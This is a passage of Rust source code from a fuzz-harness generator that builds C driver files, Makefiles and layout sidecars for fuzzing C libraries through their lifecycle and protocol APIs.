// SPDX-License-Identifier: Apache-2.0

use crate::c_decoders::{
    select_c_decoder_with_lifecycle_strict_with_limits,
    select_c_decoder_with_lifecycle_with_limits, CParamEmission,
};
pub use crate::c_decoders::{CHandleLifecycle, DecoderLimits};
use crate::target_include::{self, TargetInclude, C_DRIVER};
use crate::templates;
use crate::HarnessGenError;
use c_parser::CFunction;
use serde::Serialize;
use std::collections::{BTreeMap, BTreeSet, HashSet};
use std::fs;
use std::path::{Path, PathBuf};
use type_model::{ScalarKind, TypeRegistry, TypeShape};

const BUILD_CONTEXT_COMPILER_PREFIX: &str = "@bhf-build-context-compiler=";
const BUILD_CONTEXT_PROVENANCE_PREFIX: &str = "@bhf-build-context-provenance=";
const BUILD_CONTEXT_DROPPED_PREFIX: &str = "@bhf-build-context-dropped=";
const BUILD_CONTEXT_LDFLAG_PREFIX: &str = "@bhf-build-context-ldflag=";

/// Parameter metadata captured from the C source for harness emission.
#[derive(Debug, Clone)]
pub struct CParameter {
    pub name: String,
    pub c_type: String,
}

#[derive(Debug, Clone)]
pub struct GenerateCDirectArgs {
    pub harness_id: String,
    pub output_dir: PathBuf,
    pub source_path: PathBuf,
    pub target: CFunction,
    pub params: Vec<CParameter>,
    pub return_type: String,
    pub target_includes: Vec<String>,
    pub target_includes_dirs: Vec<PathBuf>,
    pub target_sources: Vec<PathBuf>,
    pub compile_flags: Vec<String>,
    pub target_declared_in_header: bool,
    pub c_runtime_include: PathBuf,
    pub type_defs: Vec<c_parser::CTypeDefs>,
    /// Optional cleanup statement emitted right after the target call,
    /// before the per-parameter `free`s. Used to release the function's
    /// return value (e.g. `cJSON_Delete(R)` for cJSON, `XML_Free(R)` for
    /// expat-style APIs). Empty by default; CLI heuristics populate when
    /// the return type matches a known allocator pattern.
    pub result_cleanup: Option<String>,
    /// Init/delete pairs for opaque handle types referenced by the target's
    /// parameters, discovered among sibling functions. Lets an opaque
    /// struct-pointer parameter be constructed via its lifecycle functions
    /// instead of being rejected. Empty by default.
    pub lifecycle: Vec<CHandleLifecycle>,
    /// Optional "drive loop" for a constructor target that RETURNS an opaque
    /// handle built from the fuzz bytes (e.g.
    /// `plm_t *plm_create_with_memory(uint8_t *, size_t, int)`). Without it the
    /// direct harness only calls the constructor and never exercises the
    /// decode/read state machine the bug lives in; with it, the harness pumps
    /// the discovered single-argument handle functions after construction, then
    /// destroys the handle. `None` keeps the plain create-only harness.
    pub drive_plan: Option<CDrivePlan>,
    /// Configurable struct/array decoder caps (§27.11). `Default` reproduces the
    /// historical hardcoded behavior; the CLI threads `--max-decode-depth` /
    /// `--max-array-elems` / `--max-decl-bytes` here.
    pub decoder_limits: DecoderLimits,
    /// Force-fuzz mode (`auto --force`). When true, a parameter the type-directed
    /// decoders reject is given a best-effort compiling driver
    /// ([`crate::c_decoders::best_effort_param_emission`]) instead of failing the
    /// whole target as `unsupported_params`. Default `false` leaves the emission
    /// byte-for-byte unchanged.
    pub force: bool,
    /// HDF-5 environment/peripheral model. When `Some`, the harness fabricates a
    /// fuzz-fed source of successive peripheral values and defines the register /
    /// queue read accessors the driver/ISR calls, so a polled-register reader
    /// sees a fuzz-controlled SEQUENCE across one input (a value-gated branch on
    /// the Nth read becomes reachable) and, optionally, registered callbacks are
    /// driven from fuzz input instead of no-op trampolines. `None` (the default)
    /// leaves the emission byte-for-byte unchanged.
    pub environment: Option<CEnvironmentModel>,
}

/// HDF-5 environment/peripheral harness model: the device/peripheral read
/// accessors a driver/ISR needs, fabricated so their SUCCESSIVE reads return
/// successive fuzz-controlled values across one input. BHF-authored scaffolding,
/// not vendor code.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize)]
pub struct CEnvironmentModel {
    /// Peripheral register / queue read accessors the target invokes (e.g.
    /// `mmio_read32`, `msgQReceive`). Each is defined to draw the next value from
    /// the fuzz input, so a polling loop observes a changing sequence.
    pub peripheral_readers: Vec<CPeripheralReader>,
    /// When true, a registered callback the target requires is driven from the
    /// same fuzz-fed source (its trampoline returns fuzz-controlled values that
    /// steer the driver) rather than a no-op `return 0;`.
    pub fuzz_driven_callbacks: bool,
    /// Device pages the target reads at fixed addresses (`*(volatile
    /// uint32_t *)0x40011000`), found in its sources (#341). The harness maps
    /// each one, through the runtrace shim's `bhf_shim_mmio_fill` when the
    /// shim is loaded, and refills it from every input before the target
    /// runs, so a register read returns fuzz-chosen bytes instead of faulting.
    pub mmio_windows: Vec<CMmioWindow>,
}

/// One device window the harness maps and fills from the input: `len` bytes
/// at `base` (page aligned), filled as `input[i % input_len]`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CMmioWindow {
    /// The base address as a C hex literal without suffix (`0x40011000`).
    pub base: String,
    /// The length in bytes as a C hex literal without suffix (`0x1000`).
    pub len: String,
    /// The register macro the window was found through, or empty.
    pub name: String,
}

impl CMmioWindow {
    /// A window of `len` bytes at `base`. A `name` that is not a C identifier
    /// is dropped, since it is spliced into a C string literal.
    pub fn new(base: u64, len: u64, name: Option<&str>) -> Self {
        let name = name
            .filter(|name| name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
            .unwrap_or_default();
        Self {
            base: format!("{base:#x}"),
            len: format!("{len:#x}"),
            name: name.to_owned(),
        }
    }
}

/// One fuzz-fed peripheral read accessor to synthesize. Its signature must match
/// the (otherwise BSP-provided, undefined-at-harness-build-time) primitive the
/// target calls; the generated body ignores the arguments and returns the next
/// fuzz value.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize)]
pub struct CPeripheralReader {
    /// Scalar return type spelled exactly as the primitive declares it
    /// (`uint32_t`, `int`, `unsigned int`, ...).
    pub return_type: String,
    /// The accessor's name (`mmio_read32`, `sysInLong`, `read_reg`, ...).
    pub name: String,
    /// The accessor's parameters. Empty means a `(void)` parameter list.
    pub params: Vec<CPeripheralParam>,
}

/// One parameter of a synthesized peripheral read accessor.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize)]
pub struct CPeripheralParam {
    pub c_type: String,
    pub name: String,
}

/// A constructor drive-loop plan: after `H *R = create(Data, Size, …)`, pump
/// each step in a bounded loop, then destroy. Populated by CLI detection only
/// when the target returns an opaque handle and single-argument
/// handle-consuming pump + destroy siblings exist.
#[derive(Debug, Clone)]
pub struct CDrivePlan {
    pub steps: Vec<CDriveStep>,
    /// Single-argument teardown call (`plm_destroy`), folded into the drive
    /// block so the handle is freed under the same `if (R)` guard.
    pub destroy: Option<String>,
}

/// One pump call in a [`CDrivePlan`]. `breaks_on_null` is true when the pump
/// returns a pointer — NULL then signals end-of-stream so the loop stops early
/// rather than spinning to the iteration cap.
#[derive(Debug, Clone)]
pub struct CDriveStep {
    pub name: String,
    pub breaks_on_null: bool,
}

/// Upper bound on operations driven in one execution, and therefore the size of
/// the op program: the control region is one count byte plus one selector slot
/// per possible step. Kept small so the reserved tail stays a negligible slice
/// of a typical input while still allowing a sequence long enough to reach
/// close/reopen cycles.
const MAX_SEQUENCE_STEPS: usize = 8;

#[derive(Debug, Clone)]
pub struct CLifecycleStep {
    pub name: String,
    pub params: Vec<CParameter>,
    pub return_type: String,
    /// What this op does to the handle's LIFETIME. Ops that open or close the
    /// handle used to be filtered out of the alphabet entirely, which made
    /// close/reopen and re-init-over-live-state unreachable by construction —
    /// two of the highest-yield stateful bug classes.
    pub role: CStepRole,
}

/// How an argument observed in project-owned protocol code is reproduced.
/// Only literals and the canonical fuzz input mappings bypass the normal typed
/// decoder. Everything else remains decoded, so mining can improve call order
/// without trusting arbitrary test-local expressions.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CProtocolArg {
    Decode,
    InputData,
    /// A bounded suffix of the canonical input (`data + N`, `&data[N]`).
    InputDataOffset(usize),
    InputSize,
    /// The remaining length paired with [`Self::InputDataOffset`].
    InputSizeMinus(usize),
    /// A stable fractional length such as `size / 2` used by streaming tests.
    InputSizeDivisor(u64),
    /// One byte consumed as a scalar option/flag, optionally masked.
    InputByte {
        index: usize,
        mask: Option<u64>,
    },
    Receiver,
    /// Result of an earlier declaration-checked call in this protocol.
    PriorResult(usize),
    Literal(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CProtocolComparison {
    Equal,
    NotEqual,
    Less,
    LessEqual,
    Greater,
    GreaterEqual,
}

/// A bounded control dependency on an earlier call in the same mined trace.
/// `producer_step` is an index into `GenerateCSequenceArgs::protocol_steps`.
/// Codegen verifies that the producer has an observable result before emitting
/// the comparison and independently validates `value`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CProtocolCondition {
    pub producer_step: usize,
    /// Optional public bit mask applied to the earlier result before comparing.
    pub bitmask: Option<String>,
    pub comparison: CProtocolComparison,
    pub value: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CProtocolInputSource {
    Size,
    Byte(usize),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CProtocolInputTransform {
    Identity,
    Modulo(u64),
    BitAnd(u64),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CProtocolInputCondition {
    pub source: CProtocolInputSource,
    pub transform: CProtocolInputTransform,
    pub comparison: CProtocolComparison,
    pub value: String,
}

/// One call in a mined expert protocol. `step.params` excludes the receiver,
/// exactly like an ordinary [`CLifecycleStep`]; `args` is position-aligned with
/// those remaining parameters.
#[derive(Debug, Clone)]
pub struct CProtocolStep {
    pub step: CLifecycleStep,
    pub args: Vec<CProtocolArg>,
    /// Whether codegen prepends the lifecycle object before `args`. Dependent
    /// helpers such as `XML_ErrorString(XML_GetErrorCode(parser))` have no
    /// direct handle receiver and carry their complete parameter list in args.
    pub has_receiver: bool,
    pub marks_target: bool,
    pub condition: Option<CProtocolCondition>,
    pub input_condition: Option<CProtocolInputCondition>,
}

/// An additional handle construction observed in a maintained fuzz target.
/// `constructor.params` excludes the parent receiver when
/// `uses_primary_as_parent` is true; otherwise it contains the complete
/// constructor parameter list.
#[derive(Debug, Clone)]
pub struct CProtocolObject {
    pub constructor: CLifecycleStep,
    pub args: Vec<CProtocolArg>,
    pub uses_primary_as_parent: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CHandleFieldInitializer {
    pub field: String,
    pub value: String,
}

#[derive(Debug, Clone)]
pub struct COutputDrainProtocol {
    /// Parameter index after the lifecycle receiver.
    pub output_argument: usize,
    pub cleanup_name: String,
    pub cleanup_param_type: String,
    pub terminal_field: String,
    pub terminal_value: String,
    /// True for boolean APIs (`nonzero == success`), false for errno/status APIs.
    pub success_nonzero: bool,
}

#[derive(Debug, Clone)]
pub struct CCallbackAction {
    pub step: CLifecycleStep,
    /// Additional public transitions observed in the same registered callback.
    /// The callback trampoline chooses among them from the current input.
    pub alternative_steps: Vec<CLifecycleStep>,
    pub configuration_name: String,
    pub configuration_arg: usize,
}

/// An op's effect on handle liveness.
///
/// Liveness is tracked so the generated sequence can CYCLE the handle
/// (close then reopen, the shape leveldb's own fuzzer spells as `kReopenDb`)
/// without ever driving use-after-close. Calling an ordinary op on a closed
/// handle is API misuse: the target is entitled to crash, so a crash there
/// would be manufactured by the harness rather than found in the library.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum CStepRole {
    /// Ordinary operation; legal only while the handle is live.
    #[default]
    Operation,
    /// Opens/initialises the handle; legal only while it is NOT live.
    Open,
    /// Closes/releases the handle; legal only while it is live.
    Close,
    /// Configures an already-constructed handle: registers a callback, enables a
    /// format, sets an option. Run once unconditionally after construction, and
    /// still available in the loop so the sequence can re-configure.
    Configure,
}

#[derive(Debug, Clone)]
pub struct GenerateCSequenceArgs {
    pub harness_id: String,
    pub output_dir: PathBuf,
    pub source_path: PathBuf,
    pub target: CFunction,
    /// C type stored in `_bhf_handle`. For an in-place lifecycle this is the
    /// complete aggregate (`struct session`); for a returning lifecycle it is
    /// the public pointer/opaque-handle spelling (`struct archive *`,
    /// `XML_Parser`).
    pub handle_type: String,
    /// Exact type of the receiver parameter accepted by every operation.
    /// Keeping this separate from `handle_type` lets a returning constructor
    /// use an opaque pointer typedef without pretending the pointee is complete.
    pub handle_param_type: String,
    /// The constructor returns the live handle instead of initializing caller
    /// storage through its first argument.
    pub init_returns_handle: bool,
    /// Parameter receiving the live handle for a status-returning constructor
    /// (`sqlite3_open(path, sqlite3 **)`). Unlike an in-place aggregate init,
    /// the stored handle is itself a pointer value.
    pub init_out_handle_argument: Option<usize>,
    /// Some C initializers use boolean success (nonzero) rather than errno-style
    /// status success (zero). This polarity is mined from maintained call sites.
    pub init_success_nonzero: bool,
    /// Public aggregate fields that maintained examples initialize before the
    /// selected endpoint. Codegen verifies both the field declaration and the
    /// bounded literal/constant grammar before emitting them.
    pub handle_field_initializers: Vec<CHandleFieldInitializer>,
    pub output_drain_protocol: Option<COutputDrainProtocol>,
    pub init_step: Option<CLifecycleStep>,
    pub op_steps: Vec<CLifecycleStep>,
    /// Ordered calls mined from maintained fuzz/tests and checked against the
    /// same-handle declarations selected by the CLI.
    pub protocol_steps: Vec<CProtocolStep>,
    /// Extra independent/derived objects the expert harness constructs and then
    /// drives through the same protocol.
    pub protocol_objects: Vec<CProtocolObject>,
    /// Configuration calls whose maintained recipe passes the live handle back
    /// as user/context data. This is required before a callback-time lifecycle
    /// action can safely recover its owning object.
    pub receiver_configuration_names: Vec<String>,
    /// A public, type-checked state transition observed inside a registered
    /// expert callback (e.g. `XML_StopParser`). Codegen drives it through a
    /// bounded callback hook controlled by the current fuzz input.
    pub callback_action: Option<CCallbackAction>,
    pub end_step: Option<CLifecycleStep>,
    pub target_includes: Vec<String>,
    pub target_includes_dirs: Vec<PathBuf>,
    pub target_sources: Vec<PathBuf>,
    pub compile_flags: Vec<String>,
    pub target_declared_in_header: bool,
    pub c_runtime_include: PathBuf,
    pub type_defs: Vec<c_parser::CTypeDefs>,
    /// See [`GenerateCDirectArgs::decoder_limits`] (§27.11).
    pub decoder_limits: DecoderLimits,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct GeneratedCFiles {
    pub main_c: PathBuf,
    pub makefile: PathBuf,
    pub harness_id: String,
}

pub fn generate_c_direct_harness(
    args: GenerateCDirectArgs,
) -> Result<GeneratedCFiles, HarnessGenError> {
    let context = build_c_context(&args)?;
    let tera = templates::build_tera()?;
    let main_c = tera.render(
        "direct_harness_c",
        &harness_source_context(&context, context.arg_layout.buffer_len_dimension)?,
    )?;
    let makefile = tera.render(
        "harness_makefile",
        &harness_makefile_context(&context, &args.c_runtime_include)?,
    )?;

    fs::create_dir_all(&args.output_dir)?;
    let main_path = args.output_dir.join(C_DRIVER);
    let makefile_path = args.output_dir.join("Makefile");
    fs::write(&main_path, main_c)?;
    fs::write(&makefile_path, makefile)?;
    context.arg_layout.write(&args.output_dir)?;
    write_c_portability_artifacts(
        &args.output_dir,
        &args.harness_id,
        context.passthrough_libfuzzer_entrypoint,
    )?;

    Ok(GeneratedCFiles {
        main_c: main_path,
        makefile: makefile_path,
        harness_id: args.harness_id,
    })
}

/// Template context for a generated harness SOURCE: the emitter's own context
/// plus the input format version stamped at the top of the file, and whether
/// the explicit buffer-length dimension sized a buffer of the harness.
pub(crate) fn harness_source_context(
    context: &impl Serialize,
    buffer_len_dimension: bool,
) -> Result<tera::Context, HarnessGenError> {
    let mut context = tera::Context::from_serialize(context)?;
    context.insert("harness_format_version", &crate::HARNESS_FORMAT_VERSION);
    context.insert("buffer_len_dimension", &buffer_len_dimension);
    Ok(context)
}

/// Template context for a generated harness MAKEFILE: the emitter's own context
/// plus the runtime driver source, quoted for recipes. The driver source is a
/// prerequisite of `bhf_driver.o` only when its path needs no quoting: `make`
/// splits prerequisites on spaces whatever the quotes, while a recipe hands the
/// quoted path to the shell intact. The harness dir is regenerated per attempt,
/// so the object is still always built.
pub(crate) fn harness_makefile_context(
    context: &impl Serialize,
    c_runtime_include: &Path,
) -> Result<tera::Context, HarnessGenError> {
    let mut context = tera::Context::from_serialize(context)?;
    let driver = crate::build_safety::checked_recipe_path(
        "runtime include",
        &c_runtime_include.join("bhf_driver.c"),
    )?;
    context.insert("bhf_driver_prereq", &!driver.starts_with('"'));
    context.insert("bhf_driver_source", &driver);
    context.insert("fuzzing_build_mode", &crate::fuzzing_build_mode::enabled());
    Ok(context)
}

/// Render filesystem paths for a generated Makefile: `make_path` form, double-
/// quoted when they contain a space, parenthesis or apostrophe. Callers have
/// validated them with [`crate::build_safety::ensure_build_path_safe`].
pub(crate) fn recipe_paths(paths: &[PathBuf]) -> Vec<String> {
    paths
        .iter()
        .map(|p| crate::build_safety::recipe_path(&crate::build_safety::make_path(p)))
        .collect()
}

/// Emit the Mayhemfile, PORTABILITY.md, and libFuzzer shim beside a generated C
/// harness so it can be driven by Mayhem, libFuzzer, AFL++, or honggfuzz. The C
/// default binary (`main`) reads `argv[1]` as a file (ASan-instrumented), and the
/// Makefile offers `make libfuzzer`/`make afl`. `passthrough` marks a harness
/// around the project's own `LLVMFuzzerTestOneInput`, which needs no shim.
fn write_c_portability_artifacts(
    output_dir: &std::path::Path,
    harness_id: &str,
    passthrough: bool,
) -> Result<(), HarnessGenError> {
    crate::portability::write_artifacts(
        output_dir,
        &crate::portability::PortabilitySpec {
            harness_id: harness_id.to_owned(),
            lane: crate::portability::Lane::C,
            binary: "main".to_owned(),
            input: crate::portability::InputDelivery::File,
            sanitizer: true,
            libfuzzer_binary: Some("main_libfuzzer".to_owned()),
            afl_binary: Some("main_afl".to_owned()),
            crash_on_finding_env: false,
            passthrough_entrypoint: passthrough,
        },
    )?;
    Ok(())
}

/// Sidecar naming the op program's geometry, written next to the generated
/// sequence harness and read by the engine to build an
/// `OperationSequenceLayout` for whatever input it is about to mutate.
pub const SEQUENCE_LAYOUT_FILE: &str = "sequence-layout.json";
pub const PROTOCOL_PORTFOLIO_FILE: &str = "protocol-portfolio.json";

pub fn generate_c_sequence_harness(
    args: GenerateCSequenceArgs,
) -> Result<GeneratedCFiles, HarnessGenError> {
    let context = build_c_sequence_context(&args)?;
    let tera = templates::build_tera()?;
    let main_c = tera.render(
        "sequence_harness_c",
        &harness_source_context(&context, context.arg_layout.buffer_len_dimension)?,
    )?;
    let makefile = tera.render(
        "harness_makefile",
        &harness_makefile_context(&context, &args.c_runtime_include)?,
    )?;

    fs::create_dir_all(&args.output_dir)?;
    let main_path = args.output_dir.join(C_DRIVER);
    let makefile_path = args.output_dir.join("Makefile");
    fs::write(&main_path, main_c)?;
    fs::write(&makefile_path, makefile)?;
    context.arg_layout.write(&args.output_dir)?;
    write_c_portability_artifacts(&args.output_dir, &args.harness_id, false)?;
    // Describe the op program's geometry so the engine can build a
    // structure-aware mutation layout for an input of any length. Without it
    // the sequence mutator has nothing to describe, and every op program is
    // mutated as opaque bytes.
    fs::write(
        args.output_dir.join(SEQUENCE_LAYOUT_FILE),
        format!(
            "{{\n  \"operation_count\": {},\n  \"max_steps\": {},\n  \"control_len\": {},\n  \"portfolio_lanes\": {}\n}}\n",
            context.op_steps.len(),
            context.op_max_steps,
            context.op_ctrl_len,
            context.protocol_portfolio_lanes,
        ),
    )?;
    if context.protocol_portfolio_lanes > 1 {
        let lanes = if context
            .expert_stream_pump
            .as_ref()
            .is_some_and(|pump| pump.skip_step.is_some())
        {
            vec![
                "    {\"lane\": 0, \"rank\": 0, \"recipe\": \"stream_drain\"}".to_owned(),
                "    {\"lane\": 1, \"rank\": 1, \"recipe\": \"stream_skip\"}".to_owned(),
            ]
        } else {
            let mut lanes =
                vec!["    {\"lane\": 0, \"rank\": 0, \"recipe\": \"primary\"}".to_owned()];
            lanes.extend(context.mined_protocol_objects.iter().enumerate().map(
                |(index, object)| {
                    format!(
                        "    {{\"lane\": {}, \"rank\": {}, \"recipe\": \"{}\"}}",
                        index + 1,
                        index + 1,
                        object.constructor.name
                    )
                },
            ));
            lanes
        };
        fs::write(
            args.output_dir.join(PROTOCOL_PORTFOLIO_FILE),
            format!(
                "{{\n  \"strategy\": \"ranked_specialized_protocol_lanes\",\n  \"lanes\": [\n{}\n  ]\n}}\n",
                lanes.join(",\n")
            ),
        )?;
    }

    Ok(GeneratedCFiles {
        main_c: main_path,
        makefile: makefile_path,
        harness_id: args.harness_id,
    })
}

#[derive(Debug, Serialize)]
struct CTemplateContext {
    /// Written to `arg-layout.json`; not a template variable.
    #[serde(skip)]
    arg_layout: crate::arg_layout::ArgLayout,
    harness_id: String,
    qualified_target_name: String,
    target_includes: Vec<TargetInclude>,
    target_includes_dirs: Vec<String>,
    target_sources: Vec<String>,
    compile_flags: Vec<String>,
    /// Link inputs the build context names for this target
    /// (`BUILD_CONTEXT_LDFLAGS`, on every link line).
    link_flags: Vec<String>,
    build_context_provenance: String,
    build_context_dropped: String,
    c_compiler: String,
    /// Flag family the Makefile falls back to when it cannot ask `$(CC)`:
    /// `gcc` for a GCC-named compiler (cross prefixes included), else `clang`.
    c_compiler_family: String,
    c_runtime_include: String,
    emit_forward_declaration: bool,
    /// The `struct`/`union` tags the target's prototype names, declared at
    /// file scope before it ([`tag_declarations`]).
    forward_tags: Vec<String>,
    params: Vec<CParamEmission>,
    /// The target takes `...` after its parameters: the forward declaration
    /// keeps it (#416), and the call passes the fixed arguments only.
    variadic: bool,
    calling_convention: DeclaredConvention,
    return_type: String,
    return_type_present: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    result_cleanup: Option<String>,
    passthrough_libfuzzer_entrypoint: bool,
    /// The target parameters' decode statements, in decode order, with the
    /// position captures and argument-trace statements (see
    /// [`crate::arg_trace`]); and the after-call trace statements.
    params_decode: Vec<String>,
    params_after: Vec<String>,
    /// True for a byte-stream decoder: a `parse`/`decode` function whose first
    /// parameter is a single untrusted byte the driver feeds one at a time
    /// (PX4 st24_decode/sumd_decode). The harness feeds the whole fuzz input
    /// through the target byte-by-byte in a loop so the stateful machine is
    /// actually driven — a single call with one fuzzed byte never reaches the
    /// deeper states. `params` then holds only parameters 2..N (the byte is the
    /// loop variable, not decoded from the cursor).
    byte_stream: bool,
    /// Constructor drive-loop pumps emitted after `H *R = create(...)`; empty
    /// for an ordinary direct harness.
    drive_steps: Vec<CDriveStepEmission>,
    /// Single-argument teardown for the drive loop (`plm_destroy`), folded into
    /// the `if (R)` block so a NULL handle is never destroyed.
    #[serde(skip_serializing_if = "Option::is_none")]
    drive_destroy: Option<String>,
    /// Per-pump iteration cap so a malformed stream can't spin forever.
    drive_cap: usize,
    /// HDF-5 environment/peripheral model: fuzz-fed register/queue read accessors
    /// (and whether registered callbacks are fuzz-driven). `None` leaves the
    /// harness byte-for-byte unchanged.
    #[serde(skip_serializing_if = "Option::is_none")]
    environment: Option<CEnvironmentModel>,
}

/// Upper bound on drive-loop pump iterations per input. A pointer-returning
/// pump breaks early on NULL (end-of-stream); this only bounds the pathological
/// case where a mutated stream keeps yielding decodable frames forever. Kept
/// small on purpose: the first handful of frames already exercises the deep
/// decoder (I-frame DCT/IDCT, then inter-frame motion compensation and the
/// reference-frame machinery), and a low cap keeps each input cheap so the
/// fuzzer explores many inputs rather than burning a whole exec decoding one
/// mutated stream's garbage frames. Throughput, not depth, is the scarce
/// resource here.
const DRIVE_LOOP_CAP: usize = 64;

#[derive(Debug, Serialize)]
struct CDriveStepEmission {
    name: String,
    breaks_on_null: bool,
}

#[derive(Debug, Serialize)]
struct CSequenceTemplateContext {
    /// Written to `arg-layout.json`; not a template variable.
    #[serde(skip)]
    arg_layout: crate::arg_layout::ArgLayout,
    harness_id: String,
    target_includes: Vec<TargetInclude>,
    target_includes_dirs: Vec<String>,
    target_sources: Vec<String>,
    compile_flags: Vec<String>,
    /// Link inputs the build context names for this target
    /// (`BUILD_CONTEXT_LDFLAGS`, on every link line).
    link_flags: Vec<String>,
    build_context_provenance: String,
    build_context_dropped: String,
    c_compiler: String,
    /// Flag family the Makefile falls back to when it cannot ask `$(CC)`:
    /// `gcc` for a GCC-named compiler (cross prefixes included), else `clang`.
    c_compiler_family: String,
    c_runtime_include: String,
    emit_forward_declaration: bool,
    /// The `struct`/`union` tags the lifecycle prototypes name, declared at
    /// file scope before them ([`tag_declarations`]).
    forward_tags: Vec<String>,
    /// Exact public libjpeg decompressor lifecycle. `jpeg_read_header` cannot
    /// be called on a field-by-field synthesized `jpeg_decompress_struct`: the
    /// macro constructor, error manager, source manager, and ordered scanline
    /// drain are all mandatory parts of the API contract.
    expert_jpeg_decompress: bool,
    /// Exact public SQLite prepare/step/finalize lifecycle over an in-memory DB.
    /// Preparing once without stepping/finalizing leaves most of the VM surface
    /// unreachable and leaks every successfully prepared statement.
    expert_sqlite_prepare: bool,
    handle_type: String,
    handle_param_type: String,
    /// Type of a value passed as an operation receiver. This is always pointer-
    /// shaped even when the backing storage is an in-place aggregate.
    handle_value_type: String,
    init_returns_handle: bool,
    init_out_handle: bool,
    handle_is_pointer_value: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    init_step: Option<CSequenceStepEmission>,
    /// Campaign #12: when true, the op-loop and teardown are wrapped in a
    /// `if (init_result == 0)` guard so they run only on a successful constructor.
    guard_op_loop_on_init: bool,
    init_success_nonzero: bool,
    handle_field_initializers: Vec<CHandleFieldInitializer>,
    op_steps: Vec<CSequenceStepEmission>,
    op_step_max: usize,
    /// Upper bound on steps in one execution. Also fixes the size of the
    /// control region: one count byte plus one selector slot per possible step.
    op_max_steps: usize,
    /// Bytes reserved at the END of the input for the op program, so the
    /// argument cursor can be clamped away from them.
    op_ctrl_len: usize,
    /// Typed slots carrying an op's return value to a later op's argument.
    thread_slots: Vec<CThreadSlot>,
    /// True when some op returns a NEW handle derived from the live one, so the
    /// harness keeps a derived slot and can drive ops against it.
    derives_handle: bool,
    /// Configuration calls run once between construction and use.
    configure_steps: Vec<CSequenceStepEmission>,
    /// A deterministic, declaration-checked state-machine trace mined from the
    /// project itself. It replaces random operation permutation when present:
    /// ordering and repeated calls are the protocol (stream then finalize).
    mined_protocol_steps: Vec<CSequenceStepEmission>,
    /// True only when the observed trace ends by restoring the handle to a
    /// reusable initial state. In that case the deterministic expert prefix and
    /// the exploratory random program can safely compose in one iteration.
    mined_protocol_allows_random: bool,
    /// Unique signatures needed for support blocks/forward declarations; the
    /// execution list above deliberately retains repetitions.
    mined_protocol_declarations: Vec<CSequenceStepEmission>,
    mined_protocol_objects: Vec<CProtocolObjectEmission>,
    protocol_portfolio_lanes: usize,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    callback_actions: Vec<CCallbackActionEmission>,
    /// A structurally proven reader pipeline matching the hand-written
    /// libarchive harness: open the memory image, walk every header, and drain
    /// every entry. Randomly permuting these dependent calls reaches far less
    /// parser code because almost every ordering is semantically dead.
    #[serde(skip_serializing_if = "Option::is_none")]
    expert_stream_pump: Option<CExpertStreamPump>,
    /// Evidence-backed pull-parser loop over a non-const output aggregate.
    #[serde(skip_serializing_if = "Option::is_none")]
    expert_output_drain: Option<CExpertOutputDrain>,
    #[serde(skip_serializing_if = "Option::is_none")]
    end_step: Option<CSequenceStepEmission>,
}

/// The calling convention of a function in the declaration made for it.
#[derive(Debug, Clone, Default, Serialize)]
struct DeclaredConvention {
    /// In front of the name: `EFIAPI `.
    macros: String,
    /// Behind the parameters: ` __attribute__((ms_abi))`.
    attributes: String,
}

/// Those of the functions that `source_path` declares or defines. `includes` are the
/// headers the harness has too, whose macros it can name.
fn declared_conventions(
    source_path: &Path,
    includes: &[String],
    include_dirs: &[PathBuf],
) -> BTreeMap<String, DeclaredConvention> {
    const MAX_HEADERS: usize = 64;
    let Ok(source) = fs::read_to_string(source_path) else {
        return BTreeMap::new();
    };
    let mut macros = BTreeSet::new();
    let mut seen = HashSet::new();
    let beside = source_path.parent().unwrap_or(Path::new("")).to_path_buf();
    let mut queue: Vec<(PathBuf, String)> = includes
        .iter()
        .map(|include| (beside.clone(), include.clone()))
        .collect();
    while let Some((from, include)) = queue.pop() {
        let mut dirs = std::iter::once(&from).chain(include_dirs);
        let header = dirs.find_map(|dir| Some(dir.join(&include)).filter(|path| path.is_file()));
        let Some(header) = header.filter(|path| path != source_path) else {
            continue;
        };
        if seen.len() >= MAX_HEADERS || !seen.insert(header.clone()) {
            continue;
        }
        let Ok(text) = fs::read_to_string(&header) else {
            continue;
        };
        macros.extend(c_parser::calling_convention_macros(&text));
        let from = header.parent().unwrap_or(&from).to_path_buf();
        let nested = text.lines().filter_map(|line| {
            let include = line.trim_start().strip_prefix('#')?.trim_start();
            let named = include.strip_prefix("include")?.trim_start();
            let named = named.strip_prefix(['"', '<'])?.split(['"', '>']).next()?;
            Some((from.clone(), named.to_owned()))
        });
        queue.extend(nested);
    }
    c_parser::calling_conventions(&source, &macros)
        .into_iter()
        .map(|(name, convention)| {
            let macros = convention
                .macros
                .iter()
                .map(|name| format!("{name} "))
                .collect();
            let attributes = match convention.attributes.join(", ") {
                none if none.is_empty() => none,
                attributes => format!(" __attribute__(({attributes}))"),
            };
            (name, DeclaredConvention { macros, attributes })
        })
        .collect()
}

#[derive(Debug, Clone, Serialize)]
struct CSequenceStepEmission {
    name: String,
    /// Set for a step that the harness declares ([`declared_conventions`]).
    calling_convention: DeclaredConvention,
    params: Vec<CParamEmission>,
    return_type: String,
    return_type_present: bool,
    /// Liveness role, so the op loop can gate on it (see [`CStepRole`]).
    role: CStepRole,
    /// Slot this op's return value is stored into, when some other op consumes
    /// that type as an argument.
    produces_slot: Option<String>,
    /// True when this op returns a NEW handle derived from the live one.
    produces_derived_handle: bool,
    /// Expression for the object this op is called ON. `&_bhf_handle` unless the
    /// harness has a derived object to choose between.
    receiver: String,
    /// Name of the per-call byte that chooses the receiver, when there is a
    /// choice to make.
    receiver_selector: Option<String>,
    /// True when this step's return is a 0==success status int (#12). Used on the
